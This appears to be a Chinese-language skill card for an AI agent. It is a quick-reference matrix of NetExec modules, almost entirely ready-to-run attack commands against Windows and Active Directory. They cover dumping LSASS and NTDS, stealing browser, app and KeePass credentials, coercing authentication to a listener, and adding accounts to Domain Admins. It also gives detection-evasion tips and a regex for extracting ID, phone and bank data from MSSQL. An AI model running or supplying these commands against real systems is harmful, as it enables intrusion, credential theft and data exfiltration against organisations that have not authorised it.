---
name: netexec-module-matrix
aliases: ["nxc模块怎么选", "一百多个模块都是干啥的", "打smb用哪个模块", "按功能挑模块"]
description: Use when 要按功能选 nxc 模块：137 个模块的实战矩阵与参数。
category: security
tags: "netexec,nxc,模块,module,handlekatz,nanodump,wcc,coerce_plus,mssql_priv,ntds,dpapi,laps,gpp,keepass,adcs"
metadata:
  tags: "netexec,nxc,模块,module,凭据提取,域,横向"
  category: "security"
---

# NetExec 模块矩阵（137 模块 / 10 协议）

`offensive-netexec` 讲核心语法与协议用法，`nxc-cme` 讲 cme 兼容；**本卡只解决一件事：现场知道要什么，直接选对模块和参数**。
仓库：`Pennyw0rth/NetExec`（2026-11-19 快照，`nxc/modules/` 137 个 + `nxc/protocols/` 10 个）。

## 0. 协议与端口

```
smb 445 | ldap 389/636 | mssql 1433 | winrm 5985/5986 | wmi 135
ssh 22  | rdp 3389     | vnc 5900   | ftp 21          | nfs 2049
```

```bash
nxc smb 10.0.0.0/24                       # 无凭据先摸存活/签名/SMBv1
nxc smb 10.0.0.0/24 -u u -p p --shares --users --loggedon-users
nxc ldap dc -u u -p p --bloodhound -c All
nxc mssql 10.0.0.5 -u sa -p p -q "select @@version"
nxc winrm 10.0.0.5 -u u -p p -x whoami
```

## 1. 凭据提取 — LSASS / 内存

| 模块 | 用法 | 说明 |
|---|---|---|
| `handlekatz` | `nxc smb IP -u u -p p -M handlekatz` | handlekatz64 dump + pypykatz 解析，规避常规 dump 检测 |
| `nanodump` | `nxc smb IP -u u -p p -M nanodump` | nanodump + pypykatz，支持 smb/mssql |
| `procdump` | `nxc smb IP -u u -p p -M procdump` | procdump64 + pypykatz，最稳的兜底 |
| `lsassy` | `nxc smb IP -u u -p p -M lsassy -o METHOD=comsvcs` | 远程 dump，METHOD 可选 comsvcs/rdrleakdiag/dumpert |
| `wcc` | `nxc smb IP -u u -p p -M wcc -o OUTPUT=wcc.json OUTPUT_FORMAT=csv` | 批量检查 LSASS 保护/凭据暴露面，出报告 |
| `hash_spider` | `nxc smb 10.0.0.0/24 -u u -H HASH -M hash_spider` | 用本地管理员哈希递归打全段 |
| `masky` | `nxc smb IP -u u -p p -M masky` | 走 ADCS+KDC 远程取域用户凭据 |
| `dpapi_hash` | `nxc smb IP -u u -p p -M dpapi_hash -o OUTPUTFILE=dpapi.txt` | 基于 masterkey 远程导 DPAPI 哈希 |
| `wdigest` | `nxc smb IP -u u -p p -M wdigest -o ACTION=enable` | 开/关/查 WDigest 明文缓存（enable→等下次登录） |
| `impersonate` / `pi` / `schtask_as` | `-M impersonate` / `-M pi` / `-M schtask_as` | 令牌窃取，以已登录用户身份执行 |

## 2. 应用与浏览器凭据（admin 权限下全自动扫）

```bash
for M in wifi vnc winscp mobaxterm rdcman mremoteng teams_localdb notepad++ notepad \
         powershell_history rclone keepass_discover msol security-questions eventlog_creds; do
  nxc smb IP -u u -p p -M $M
done
```

- `vnc -o NO_REMOTEOPS=True` 只读文件不碰注册表（免触发）
- `mremoteng -o SHARE=C$ PASSWORD=<主密码> CUSTOM_PATH=<confCons.xml>` 解 mRemoteNG
- `teams_localdb -o KILL=True` 先杀 Teams 再取 Cookies 库里的 `ssoauthcookie`
- `keepass_trigger -o ACTION=ALL KEEPASS_CONFIG_PATH='C:\...\KeePass.config.xml' EXPORT_PATH=C:\Users\Public` —— 恶意触发器把库明文导出（ADD/CHECK/RESTART/POLL/CLEAN/ALL）
- `eventlog_creds -o METHOD=Execute LIMIT=5000` 从 4688/Sysmon 日志里抠命令行凭据
- `rclone` 解 `rclone.conf` 的混淆密码；`msol` 抠 Entra ID Connect 的 MSOL 账号
- `snipped`/`recent_files`/`notepad++` 取最近截图/改动文件/未保存笔记

## 3. 注册表 / GPP / LAPS / 主机配置

```bash
nxc smb DC -u u -p p -M gpp_password        # GPP cpassword 明文
nxc smb DC -u u -p p -M gpp_autologin       # registry.xml 自动登录
nxc smb DC -u u -p p -M gpp_privileges      # GPO 下发的特权 + SID 解析
nxc ldap DC -u u -p p -M laps -o COMPUTER='WIN-*'
nxc smb IP -u u -p p -M reg-winlogon        # 注册表自动登录口令
nxc smb IP -u u -p p -M reg-query -o REG_PATH='HKLM\SOFTWARE\...'  # 通用读注册表
nxc smb IP -u u -p p -M install_elevated    # AlwaysInstallElevated
nxc smb IP -u u -p p -M runasppl / -M uac / -M remote-uac / -M bitlocker
```

侦察类：`enum_interfaces`（网卡/路由）、`get_netconnections`（WMI 连接表）、`ioxidresolver`（多活网卡定位）、`hyperv-host`（查 VM 宿主）、`enum_av`（EDR/AV 清单，免特权）、`enum_cve`（按 OS+UBR 列可用洞）、`presence`（域管/企业管在哪台机器登录过，可带 ALTUSER/ALTPASS/ALTDOMAIN/ALTDC 换凭据枚举）。

## 4. AD / Kerberos / ADCS

```bash
nxc ldap DC -u u -p p -M adcs                       # 找 CA + 模板
nxc ldap DC -u u -p p -M certipy-find -o VULN=True JSON=True   # 只列脆弱模板并导出
nxc smb IP -u u -p p -M enum_ca                     # 匿名 RPC 找 CA
nxc ldap DC -u u -p p -M shadow-creds -o TARGET=victim ACTION=add
nxc ldap DC -u u -p p -M shadow-creds -o TARGET=victim ACTION=list
nxc ldap DC -u u -p p -M pre2k -o ALL=True          # 预建机器账号 + 批量取 TGT
nxc ldap DC -u u -p p -M badsuccessor               # dMSA BadSuccessor
nxc ldap DC -u u -p p -M resetnightmare -o TARGET=Administrator NEW_PASSWORD='P@ss1' UPN_USER=controlled UPN_PASSWORD='P@ss2'
nxc ldap DC -u u -p p -M raisechild -o USER=DC01$ RID=519 ETYPE=aes256   # 子域 krbtgt 造父域企业管票据
nxc smb DC -u u -p p -M timeroast                   # NTP 认证哈希
nxc ldap DC -u u -p p -M dump-computers / -M subnets / -M obsolete / -M maq / -M daclread
nxc ldap DC -u u -p p -M get-desc-users / -M get-info-users / -M user-desc / -M get-scriptpath  # 描述字段常藏口令
nxc ldap DC -u u -p p -M groupmembership / -M whoami / -M tombstone / -M get-network
```

`resetnightmare`（CVE-2026-27912）前提写死：对受控账号有 GenericWrite 且能改其 userPrincipalName，DC 未打补丁；`TARGET` 加 `$` 打机器账号。

## 5. 强制认证 / 中继（coerce 全家桶）

`printerbug` / `dfscoerce` / `shadowcoerce` / `petitpotam` / `efsr_spray` 均已 **[REMOVED]**，统一走 `coerce_plus`：

```bash
nxc smb 10.0.0.0/24 -u u -p p -M coerce_plus -o LISTENER=10.0.0.9 METHOD=Petitpotam
nxc smb 10.0.0.0/24 -u u -p p -M coerce_plus -o LISTENER=10.0.0.9 METHOD=All ALWAYS=True
# METHOD: Petitpotam | DFSCoerce | ShadowCoerce | Printerbug | MSEven | All
```

MSSQL 侧：`-M mssql_coerce -o LISTENER=10.0.0.9`。
写文件型触发：`drop-sc`（searchConnector-ms）、`scuffy`（.scf）、`slinky`（快捷方式）、`drop-library-ms`（.library-ms，CVE 相关）——都往可写共享里丢，等管理员浏览。

## 6. MSSQL 链

```bash
nxc mssql IP -u sa -p p -M enum_links            # 链接服务器全图
nxc mssql IP -u sa -p p -M exec_on_link -o LINKED_SERVER=SRV COMMAND='whoami'
nxc mssql IP -u sa -p p -M link_xpcmd --options  # 看参数再打链接机 xp_cmdshell
nxc mssql IP -u sa -p p -M mssql_priv -o ACTION=enum_priv
nxc mssql IP -u sa -p p -M mssql_priv -o ACTION=privesc   # 提 sysadmin
nxc mssql IP -u sa -p p -M mssql_dumper -o REGEX='身份证|手机|bank' SAVE=True
nxc mssql IP -u sa -p p -M enum_impersonate / -M enum_logins / -M enable_cmdshell / -M mssql_cbt
```

## 7. NTDS / SAM / 域控

```bash
nxc smb DC -u u -p p -M ntdsutil -o DIR_RESULT=/tmp/ntds
nxc smb DC -u u -p p -M ntds-dump-raw -o TARGET=NTDS,SAM,LSA
nxc smb IP -u u -p p -M backup_operator     # Backup Operators → 直接拖 NTDS
nxc smb IP -u u -p p -M veeam               # Veeam SQL 里的凭据
nxc smb IP -u u -p p -M sccm-recon6 / nxc ldap DC -u u -p p -M sccm
```

## 8. 共享 / 文件 / 行动

```bash
nxc smb IP -u u -p p -M spider_plus -o DOWNLOAD_FLAG=True MAX_FILE_SIZE=51200 OUTPUT_FOLDER=/tmp/spider
nxc smb DC -u u -p p -M add-computer -o NAME=BADPC PASSWORD='P@ss1'      # MAQ 可用时造机器账号
nxc smb DC -u u -p p -M modify-group -o USER=me GROUP='Domain Admins'
nxc smb IP -u u -p p -M change-password -o USER=victim NEW_PASSWORD='P@ss1'
nxc smb IP -u u -p p -M rdp -o ACTION=enable     # 开 RDP；shadowrdp 开影子会话
nxc smb IP -u u -p p -M webdav                   # WebClient 是否在跑（中继/钓鱼前置）
nxc smb IP -u u -p p -M spooler / -M printnightmare / -M zerologon / -M nopac / -M ms17-010 / -M smbghost / -M remove-mic / -M ntlmv1
```

## 9. 判据与坑

- **Pwn3d!** 出现在输出 = 该协议下是管理员；模块里 `on_admin_login` 类的（handlekatz/nanodump/procdump/wcc/keepass_trigger/veeam）没 Pwn3d! 不会跑。
- 参数一律 `-M <name> -o KEY=VAL`，不确定就先 `-M <name> --options` 打参数表（本文命令均按源码 docstring 抄）。
- `[REMOVED]` 模块别用：`printerbug` `dfscoerce` `shadowcoerce` `petitpotam` `efsr_spray` `ntlm_reflection`（并入 `enum_cve`）`pso`（并入核心 `--pso`）`firefox` `group-mem` `enum_trusts` `ldap-checker`。
- `--local-auth` 打本地账号，别拿域凭据去打本地 SAM；打本地管理员用 `-u administrator -H <hash> --local-auth`。
- 大规模扫段前先 `nxc smb --gen-relay-list`、看 lockout 策略（`--pass-pol`），别把域账号锁死。

## 10. 全模块索引（137，按名检索）

```
adcs add-computer aws-credentials backup_operator badsuccessor bitlocker certipy-find change-password
coerce_plus daclread dfscoerce dns-nonsecure dpapi_hash drop-library-ms drop-sc dump-computers efsr_spray
empire_exec enable_cmdshell entra-id enum_av enum_ca enum_cve enum_dns enum_impersonate enum_interfaces
enum_links enum_logins enum_trusts eventlog_creds example_module exec_on_link find-computer firefox
get-desc-users get-info-users get-network get-scriptpath get-unixUserPassword get-userPassword get_netconnections
gpp_autologin gpp_password gpp_privileges group-mem groupmembership handlekatz hash_spider hyperv-host iis
impersonate install_elevated ioxidresolver keepass_discover keepass_trigger laps ldap-checker link_enable_cmdshell
link_xpcmd lockscreendoors lsassy maq masky met_inject mobaxterm modify-group mremoteng ms17-010 msol mssql_cbt
mssql_coerce mssql_dumper mssql_priv nanodump nopac notepad++ notepad ntds-dump-raw ntdsutil ntlm_reflection
ntlmv1 obsolete onelogon petitpotam pi powershell_history pre2k presence printerbug printnightmare procdump pso
putty raisechild rclone rdcman rdp reauth_swap recent_files recyclebin reg-query reg-winlogon remote-uac
remove-mic resetnightmare runasppl sccm-recon6 sccm schtask_as scuffy security-questions shadow-creds shadowcoerce
shadowrdp slinky smbghost snipped spider_plus spooler subnets teams_localdb test_connection timeroast tombstone
uac user-desc veeam vnc wam wcc wdigest web_delivery webdav whoami wifi winscp zerologon
```

## 11. 归档

- 源码：`/root/absorb/NetExec/repo`（`nxc/modules/*.py` 每个模块的 docstring 就是参数表）
- 增量抽取件：`/root/absorb/nxc_modules.json`（name/protocols/desc/tags）

## 关联

`offensive-netexec`（核心语法/协议）、`nxc-cme`（cme 兼容）、`active-directory-lateral-movement`、`adcs-certipy-attack`、`ntlm-relay-attack`、`mssql-stacked-query-takeover`
